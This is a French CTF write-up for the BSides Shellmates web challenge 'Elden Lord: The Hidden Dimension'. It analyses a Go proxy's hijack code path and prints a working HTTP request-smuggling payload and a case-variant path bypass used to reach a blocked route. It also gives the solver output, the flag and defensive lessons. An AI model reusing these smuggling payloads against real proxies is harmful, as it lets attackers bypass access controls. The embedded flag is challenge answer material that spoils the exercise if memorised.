# Elden Lord: The Hidden Dimension — web (id 114, dynamic)

## Contexte et énoncé

> The proxy bars every door marked for the hidden world. But the gate and the keep do not
> count a request the same way, and in that seam a second request slips through, and the
> veil is parted.

**Auteur :** al coach  
**Service :** https://web-elden-lord.challenges.bsides.shellmates.club  
**Fichier :** `dist.zip` (proxy Go complet + backend Node)

Le challenge fournit une archive blanche : un proxy Go (`EldenPortalProxy`, port 1337) qui écoute devant un service Node (`Lands Between`, port 3000). Le proxy bloque toute requête dont le chemin contient `/hidden-dimension`, mais le backend derrière lui renvoie le secret (ici une image PNG contenant le flag) pour ce chemin.

## Analyse du proxy Go

Le code fourni dans `proxy/main.go` (et retrouvé tel quel dans le déploiement live) contient :

```go
const (
    PORT          = ":1337"
    FIRST_DIM_HOST = "127.0.0.1:3000"
    HIDDEN_PATH   = "/hidden-dimension"
)

func securityMiddleware(next http.HandlerFunc) http.HandlerFunc {
    return func(w http.ResponseWriter, r *http.Request) {
        ...
        if strings.Contains(r.URL.Path, HIDDEN_PATH) {
            http.NotFound(w, r)
            return
        }
        ...
        next(w, r)
    }
}
```

Jusqu'ici rien d'exploitable directement : `/hidden-dimension` et ses variantes contenant la chaîne sont bloqués (404 du proxy). Mais regardons le handler par défaut, `handleFirstDimension` :

```go
func handleFirstDimension(w http.ResponseWriter, r *http.Request) {
    hasBody := r.ContentLength > 0 || len(r.TransferEncoding) > 0
    if !hasBody {
        firstDimProxy.ServeHTTP(w, r)   // GET sans corps : reverse proxy classique
        return
    }

    body, err := io.ReadAll(r.Body)
    ...
    clientConn, clientBuf, err := hj.Hijack()
    ...
    backendConn, err := net.DialTimeout("tcp", FIRST_DIM_HOST, 5*time.Second)
    ...
    // Réécrit la requête (méthode, chemin, en-têtes, Content-Length) puis :
    buf.Write(body)
    backendConn.Write(buf.Bytes())

    if clientBuf.Reader.Buffered() > 0 {
        extra := make([]byte, clientBuf.Reader.Buffered())
        n, _ := clientBuf.Read(extra)
        backendConn.Write(extra[:n])
    }
    ...
}
```

### La faille : deux lectures différentes de la requête

Quand la requête a un corps (`Content-Length > 0`), le proxy ne passe pas par `httputil.ReverseProxy` : il **hijacke** la connexion client, lit exactement `Content-Length` octets du corps, réécrit la requête vers le backend, puis écrit les octets **supplémentaires déjà en tampon** (`clientBuf.Reader.Buffered()`) sur la même connexion backend.

Autrement dit :

- le proxy Go a déjà validé la **première** requête avec `securityMiddleware` (chemin autorisé) ;
- si on envoie dans le même paquet TCP/TLS, juste après le corps de la première requête, une **deuxième requête HTTP complète** (pipelining), elle n'est jamais repassée dans le middleware : elle est copiée telle quelle au backend ;
- le backend, qui utilise un serveur HTTP keep-alive, traite la première requête puis la deuxième (`GET /hidden-dimension`), et renvoie les deux réponses à la suite.

C'est exactement le thème de l'énoncé : « the gate and the keep do not count a request the same way, in that seam a second request slips through ».

## Exploitation

### 1. Requête pipelinée

On ouvre une connexion TLS vers `web-elden-lord.challenges.bsides.shellmates.club:443` et on envoie en **un seul `sendall`** :

```http
POST / HTTP/1.1
Host: web-elden-lord.challenges.bsides.shellmates.club
Connection: keep-alive
Content-Length: 1
Content-Type: application/x-www-form-urlencoded

xGET /hidden-dimension HTTP/1.1
Host: web-elden-lord.challenges.bsides.shellmates.club
Connection: close

```

Le corps de la première requête est `x` (1 octet). Tout ce qui suit (la requête `GET /hidden-dimension`) est lu par le serveur Go dans son buffer et transmis brut au backend après la première requête.

La réponse brute contient :

1. la réponse à `POST /` (un 404 Express du backend) ;
2. la réponse à la requête smuggled :

```http
HTTP/1.1 200 OK
x-powered-by: Express
content-type: image/png
x-hidden-dimension: Thou hast slipped the seams of the world. Render what the flame has written.
content-length: 832358
...
<PNG ...>
```

Le header `x-hidden-dimension` confirme le bypass. L'image PNG de 1280×720 montre Messmer et, en bas, le texte jaune :

```text
shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

### 2. Script solveur

Le script `challenges/web/elden-lord-the-hidden-dimension/solve.py` implémente le smuggling, parse les deux réponses HTTP avec leurs `Content-Length`, sauvegarde `hidden.png`, et vérifie le texte via un OCR indicatif (crop de la bande jaune + `tesseract`). Il écrit aussi `hidden_flag.txt`.

```bash
cd challenges/web/elden-lord-the-hidden-dimension
python3 solve.py
```

Sortie réelle :

```text
[*] Envoi de la requête pipelinée (POST / + GET /hidden-dimension)…
[*] 2 réponse(s) HTTP reçue(s), 833060 octets
[*] Réponse cachée : HTTP/1.1 200 OK | Content-Type: image/png | 832358 octets
[+] Image sauvée : .../hidden.png
[+] Flag (texte lisible sur l'image) : shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

L'image `hidden.png` est conservée dans le dossier du challenge pour vérification visuelle ; le crop du flag est très lisible et l'OCR à seuil élevé retrouve la même chaîne.

### Variante observée sur le déploiement live

En plus du proxy Go, le déploiement live expose le backend via Express, dont les routes sont **insensibles à la casse** par défaut. Le contrôle du proxy Go, lui, est sensible à la casse (`strings.Contains(r.URL.Path, "/hidden-dimension")`). Ainsi, une requête directe :

```http
GET /HIDDEN-DIMENSION HTTP/1.1
```

(ou `/Hidden-Dimension/echo` pour la route d'écho qui renvoie les en-têtes reçus) passe le contrôle du proxy et est bien routée par Express vers le handler `/hidden-dimension`. C'est une seconde incohérence du même type. Le `solve.py` fourni utilise volontairement le **smuggling** décrit dans la source, qui est la solution whitebox prévue et fonctionne aussi bien ; la variante de casse est une bonne illustration supplémentaire du « gate vs keep ».

![PNG renvoyé par le backend avec x-hidden-dimension](img/bsides/hidden-dimension.png)

*Le PNG exfiltré par request smuggling : le flag est écrit en jaune dans le header `x-hidden-dimension`.*

## Résolution / flag

```text
shellmates{sl1pp3d_thr0ugh_th3_s34ms}
```

## Pourquoi ça marche / leçons débutant

- **Request smuggling HTTP/1.1** : le danger naît d'une divergence de parsing entre deux composants. Ici, le proxy valide une requête déjà parsée puis écrit au backend des octets bruts supplémentaires qu'il n'a pas analysés.
- **Chemins de code différents selon la présence d'un corps** : le middleware de sécurité n'est appliqué qu'au niveau Go ; dès qu'on emprunte le tunnel TCP brut (`Hijack`), la deuxième requête échappe à cette vérification.
- **Ne pas mélanger corps et bytes excédentaires** : quand on hijack une connexion, il faut vider/analyser `clientBuf.Reader.Buffered()` ou refuser tout excédent ; sinon tout pipeline passe en aveugle. Un reverse proxy robuste reconstruit la requête à partir d'une représentation canonique et ne relaie jamais d'octets non parsés.
- **Normalisation des chemins** : vérifier un chemin avec `strings.Contains` sur la casse exacte est fragile dès que le backend route en insensible à la casse ou décode différemment (`%2f`, `%2e`, etc.).
- **Smuggling côté client en TLS** : il faut envoyer les deux requêtes dans le même `sendall` pour qu'elles arrivent dans le même tampon `bufio.Reader` du serveur Go ; sinon la deuxième requête peut être lue par un autre cycle et ne pas se retrouver dans `Buffered()`.
